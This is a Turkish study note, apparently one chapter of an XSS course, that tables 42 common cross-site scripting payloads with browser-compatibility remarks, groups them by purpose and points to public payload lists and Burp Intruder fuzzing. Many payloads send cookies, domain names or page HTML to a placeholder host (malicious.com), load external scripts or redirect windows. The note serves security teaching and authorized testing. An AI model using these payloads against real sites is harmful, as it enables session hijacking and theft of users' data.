---
title: "Bölüm 6 - Sık Kullanılan XSS Payload Listesi"
ana-not: "[[00_XSS_İndeks]]"
tarih: 2026-12-18
aliases:
  - XSS Payload Listesi
  - XSS Payloads
  - Hazır Payload Listeleri
tags:
  - siber-guvenlik
  - web
  - xss
  - payload
---

# Bölüm 6 - Sık Kullanılan XSS Payload Listesi

> 📚 [İndeks](00_XSS_%C4%B0ndeks.md)

## 1. Giriş
Güvenlik sistemleri tarafından bazı XSS payload'ları engellenmiş olabilir ya da hedef sistemin yapısı gereği gönderilen payload'lar çalışmayabilir. Bu durumda farklı işlevleri olan payload'lar kullanılabilir. Sayfada uyarısı kutusu çıkarma, oturum kimliğini çalma gibi birçok işlevi olan ve sık kullanılan payload'lar aşağıda bulunan tabloda verilmiştir. Bu örnekleri artırmak mümkündür. Gerektiğinde manuel olarak da hedef sistemin yapısına göre payload hazırlanması mümkün olabilmektedir.

> [!NOTE]
> Tablodaki **payload** ve **açıklama** sütunları kaynak metinden **birebir** alınmıştır. Son sütun ("Modern tarayıcıda") sonradan eklendi: Bazı payload'lar yalnızca eski tarayıcılarda (Internet Explorer) çalışır ya da belirli bir bağlam gerektirir; deneme yaparken boşuna zaman kaybetmemek için işaretlendi.
> - ✅ Çalışır · ⚠️ Bağlama / tarayıcıya bağlı · ❌ Modern tarayıcıda çalışmaz
> - `malicious.com` / `example.com` adresleri örnektir; gerçek testte bunun yerine **kendi kontrol ettiğin** sunucu (ör. Burp Collaborator) kullanılır ([Bölüm 5 - Blind XSS](05_Blind_XSS.md)).

## 2. Payload Listesi

| # | Payload | Açıklama | Modern tarayıcıda |
|---|---|---|---|
| 1 | `<script>alert('XSS')</script>` | Basit bir uyarı kutusu gösterir, XSS'in çalıştığını doğrular. | ✅ |
| 2 | `<script>alert(document.cookie)</script>` | Kullanıcının çerez bilgilerini gösterir. | ✅ |
| 3 | `<script>alert(document.domain)</script>` | Sayfanın domain bilgisini gösterir. | ✅ |
| 4 | `<img src="x" onerror="alert('XSS')">` | Hatalı bir resim yüklemesi sonucu alert fonksiyonu çalıştırır. | ✅ |
| 5 | `<svg/onload=alert('XSS')>` | SVG grafik yüklenirken alert fonksiyonu çalıştırır. | ✅ |
| 6 | `"><script>alert('XSS')</script>` | Kapanmayan bir HTML etiketi içerisinde script çalıştırır. | ✅ |
| 7 | `<body onload=alert('XSS')>` | Body etiketi yüklendiğinde script çalıştırır. | ✅ |
| 8 | `<iframe src="javascript:alert('XSS')">` | İframe içerisinde JavaScript kodu çalıştırır. | ✅ |
| 9 | `<input type="text" value="<script>alert('XSS')</script>">` | Input alanına script enjekte eder. | ❌ Script öznitelik değerinin içinde kalır, çalışmaz; önce `">` ile çıkmak gerekir |
| 10 | `javascript:alert('XSS')` | Bir bağlantı üzerinden doğrudan JavaScript kodu çalıştırır. | ⚠️ Yalnızca `href`/`src` gibi adres alanına yazıldığında |
| 11 | `onmouseover="alert('XSS')"` | Fare imleci üzerine geldiğinde script çalıştırır. | ⚠️ Bir etiketin içine yazıldığında ve fare üstüne gelince |
| 12 | `"><iframe src="javascript:alert('XSS')"></iframe>` | İframe içinde zararlı JavaScript çalıştırır. | ✅ |
| 13 | `<script src="http://example.com/malicious-code.js"></script>` | Harici bir JavaScript dosyasını yükler ve çalıştırır. | ✅ (CSP varsa engellenebilir) |
| 14 | `"><img src="javascript:alert('XSS')">` | Resim elementi üzerinden JavaScript kodu çalıştırır. | ❌ Modern tarayıcılar `img src` içinde `javascript:` çalıştırmaz |
| 15 | `<div style="background:url('javascript:alert('XSS')')"></div>` | CSS içinde JavaScript kodu çalıştırır. | ❌ Yalnızca eski Internet Explorer'da çalışırdı |
| 16 | `<script>document.write('<img src="x" onerror="alert('XSS')">')</script>` | Document üzerine script yazarak XSS çalıştırır. | ❌ Yazıldığı haliyle tırnak hatası var (`'XSS'` dıştaki tek tırnaklı metni kapatır); `alert(1)` ile çalışır |
| 17 | `<a href="javascript:alert('XSS')">Click me!</a>` | Kullanıcı tıkladığında JavaScript kodu çalıştırır. | ✅ |
| 18 | `<embed src="javascript:alert('XSS')">` | Embed etiketi ile JavaScript kodu çalıştırır. | ⚠️ Tarayıcıya göre değişir, çoğu modern tarayıcıda engellenir |
| 19 | `<object data="javascript:alert('XSS')">` | Object etiketi ile JavaScript kodu çalıştırır. | ⚠️ Tarayıcıya göre değişir, çoğu modern tarayıcıda engellenir |
| 20 | `<style>@import 'javascript:alert("XSS")';</style>` | Stil tanımı içinde JavaScript çalıştırır. | ❌ Yalnızca eski Internet Explorer'da çalışırdı |
| 21 | `"><style>@import 'javascript:alert("XSS")';</style>` | Kapanmayan bir HTML etiketi içerisinde stil üzerinden XSS çalıştırır. | ❌ Yalnızca eski Internet Explorer'da çalışırdı |
| 22 | `<script>fetch("http://malicious.com/?cookie="+document.cookie)</script>` | Kullanıcının çerezlerini çalar ve belirtilen siteye gönderir. | ✅ (`HttpOnly` çerezler gönderilmez) |
| 23 | `<script>document.location='http://malicious.com/?cookie=' + document.cookie;</script>` | Kullanıcının çerezlerini çalar ve belirtilen siteye gönderir. | ✅ (`HttpOnly` çerezler gönderilmez) |
| 24 | `<script>new Image().src='http://malicious.com/?data=' + document.domain;</script>` | Kullanıcının domain bilgisini çalar ve belirtilen siteye gönderir. | ✅ |
| 25 | `<script>new Image().src='http://malicious.com/?data=' + encodeURIComponent(document.body.innerHTML);</script>` | Sayfanın HTML içeriğini çalar ve belirtilen siteye gönderir. | ✅ |
| 26 | `<script>fetch('https://malicious.com', { method: 'POST', body: JSON.stringify({cookie: document.cookie, location: document.location}) });</script>` | Çerezler ve URL bilgileri gibi hassas bilgileri belirtilen siteye gönderir. | ✅ (`HttpOnly` çerezler gönderilmez) |
| 27 | `<script>document.cookie='username=; expires=Thu, 01 Jan 1970 00:00:01 GMT;';</script>` | Kullanıcının çerezlerini siler. | ✅ Yalnızca `HttpOnly` olmayan `username` çerezini siler |
| 28 | `<script>document.domain='malicious.com';</script>` | Sayfa domainini değiştirir, potansiyel olarak güvenlik politikalarını etkiler. | ❌ Hata verir; `document.domain` yalnızca sitenin üst alan adına ayarlanabilir ve artık kullanımdan kaldırılıyor |
| 29 | `"><script>document.location='http://malicious.com?cookie=' + document.cookie;</script>` | Çerez bilgilerini dış bir sunucuya gönderir. | ✅ (`HttpOnly` çerezler gönderilmez) |
| 30 | `"><script>document.location='javascript:alert(document.cookie)';</script>` | Kullanıcı çerez bilgilerini uyarı olarak gösterir. | ✅ |
| 31 | `"><script>document.location='javascript:alert(document.domain)';</script>` | Domain bilgisini uyarı olarak gösterir. | ✅ |
| 32 | `<script>xhr=new XMLHttpRequest();xhr.open('GET','https://malicious.com?cookie='+document.cookie,true);xhr.send();</script>` | AJAX kullanarak çerez bilgilerini bir sunucuya gönderir. | ✅ (`HttpOnly` çerezler gönderilmez) |
| 33 | `<script>xhr=new XMLHttpRequest();xhr.open('GET','https://malicious.com?data='+document.domain,true);xhr.send();</script>` | AJAX kullanarak domain bilgisini bir sunucuya gönderir. | ✅ |
| 34 | `<script>var img=document.createElement('img');img.src='https://malicious.com?cookie='+document.cookie;document.body.appendChild(img);</script>` | Çerez bilgilerini bir resim isteği üzerinden çalar. | ✅ (`HttpOnly` çerezler gönderilmez) |
| 35 | `<script>var img=document.createElement('img');img.src='https://malicious.com?data='+document.domain;document.body.appendChild(img);</script>` | Domain bilgisini bir resim isteği üzerinden çalar. | ✅ |
| 36 | `<script>document.write('<iframe src="http://malicious.com?cookie=' + document.cookie + '"></iframe>');</script>` | Çerez bilgilerini içeren bir iframe oluşturur ve gönderir. | ✅ (`HttpOnly` çerezler gönderilmez) |
| 37 | `<script>document.write('<iframe src="http://malicious.com?data=' + document.domain + '"></iframe>');</script>` | Domain bilgisini içeren bir iframe oluşturur ve gönderir. | ✅ |
| 38 | `<script>localStorage.setItem('data', document.cookie);</script>` | Çerez bilgilerini yerel depolamaya kaydeder. | ✅ |
| 39 | `<script>sessionStorage.setItem('data', document.domain);</script>` | Domain bilgisini oturum depolamasına kaydeder. | ✅ |
| 40 | `<script>top.location=document.referrer;</script>` | Sayfanın kaynağını üst çerçeveye yönlendirir. | ✅ |
| 41 | `<script>window.opener.location='http://malicious.com';</script>` | Açılan pencerenin ana sayfasını kötü amaçlı bir siteye yönlendirir. | ⚠️ Sayfa başka bir pencere tarafından açıldıysa (`window.opener` varsa) |
| 42 | `<script>window.parent.location='http://malicious.com';</script>` | Ebeveyn pencerenin konumunu kötü amaçlı bir siteye yönlendirir. | ⚠️ Sayfa bir iframe içindeyse |

## 3. Payload'ları Gruplara Göre Okuma

| Grup | Satırlar | Ne işe yarar? |
|---|---|---|
| **Doğrulama (PoC)** | 1-3 | Kodun çalıştığını kanıtlar; `document.domain` hangi sitenin bağlamında çalıştığını gösterir |
| **`<script>` olmadan** | 4-5, 7-8, 10-11, 17-19 | Olay işleyicileri (`onerror`, `onload`) ve `javascript:` adresleri; yalnızca `<script>` kelimesini engelleyen filtreleri atlatır ([Bölüm 1](01_XSS_Giri%C5%9F.md)) |
| **Öznitelikten çıkma** | 6, 12, 14, 21, 29-31 | Baştaki `">`, girdinin yazıldığı öznitelik değerini (`value="..."`) ve etiketi kapatır; ardından yeni etiket açılır |
| **Veri sızdırma** | 22-26, 32-37 | Çerez, domain veya sayfa içeriğini dış sunucuya istek olarak gönderir (`fetch`, `new Image()`, `XMLHttpRequest`, `iframe`) |
| **Harici script yükleme** | 13 | Asıl zararlı kod dışarıdaki bir `.js` dosyasında durur; payload kısa kalır |
| **Yönlendirme ve diğer** | 27-28, 38-42 | Çerez silme, depolamaya yazma, sayfayı başka adrese yönlendirme |

> [!TIP]
> Satır 6'daki `">` mantığı: Girdi `<input value="BURAYA">` içine yazılıyorsa, `">` önce tırnağı sonra etiketi kapatır:
> ```html
> <input value=""><script>alert('XSS')</script>">
> ```
> Bu yüzden önce girdinin sayfada **hangi bağlama** düştüğüne bakılır ([Bölüm 2](02_Reflected_XSS.md)), payload ona göre seçilir.

> [!IMPORTANT]
> Veri sızdırma payload'larının hepsi `document.cookie` okur; oturum çerezinde **`HttpOnly`** varsa çerez bu yolla **alınamaz** ([Bölüm 1](01_XSS_Giri%C5%9F.md)). Yine de aynı payload'lar sayfa içeriğini (`document.body.innerHTML`), `localStorage`'daki token'ları veya kurbanın ekranındaki verileri sızdırabilir.

## 4. Hazır Payload Listeleri
İnternet üzerinde paylaşılmış ve XSS zafiyeti tarama aşamasında tercih edilen payload listelerinin adresleri aşağıda verilmiştir. Bu listelerde bulunan payload'lar manuel olarak ya da fuzzing aracı ile kullanılabilmektedir.

| Kaynak | Bağlantı | Ne içerir? |
|---|---|---|
| PayloadsAllTheThings - XSS Injection | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection | Bağlama göre ayrılmış payload'lar, filtre atlatma teknikleri ve açıklamalar |
| SecLists - Fuzzing/XSS | https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/XSS | Intruder / ffuf ile fuzzing için düz liste dosyaları |
| payloadbox - xss-payload-list | https://github.com/payloadbox/xss-payload-list | Geniş, tek dosyalık payload listesi |
| AwesomeXSS | https://github.com/s0md3v/AwesomeXSS | XSS kaynakları, payload'lar ve atlatma teknikleri derlemesi |
| pgaijin66 - XSS-Payloads | https://github.com/pgaijin66/XSS-Payloads | Payload listeleri ve XSS ile ilgili notlar |

> [!TIP]
> Listeyi fuzzing ile denemek için dosya Burp **Intruder**'da **Payloads → Load** ile yüklenir ([Burp Suite - Intruder](../Burp_Suite/06_Intruder.md)). Sonuçlarda yanıtında payload'ın **kodlanmadan** (`<` olarak, `&lt;` değil) döndüğü satırlar aranır; bunu otomatik görmek için Intruder ayarlarındaki **Grep - Match**'e payload'ın bir parçası yazılabilir.

> [!WARNING]
> Bu payload'lar yalnızca izinli hedeflerde ve kendi lab ortamında kullanılmalıdır. Veri sızdırma payload'larını gerçek kişilerin tarayıcısında çalıştırmak suçtur.

---
> 📚 [İndeks](00_XSS_%C4%B0ndeks.md) · ⬅️ [Bölüm 5](05_Blind_XSS.md) · ➡️ [Bölüm 7](07_Oturum_Ele_Ge%C3%A7irme.md)
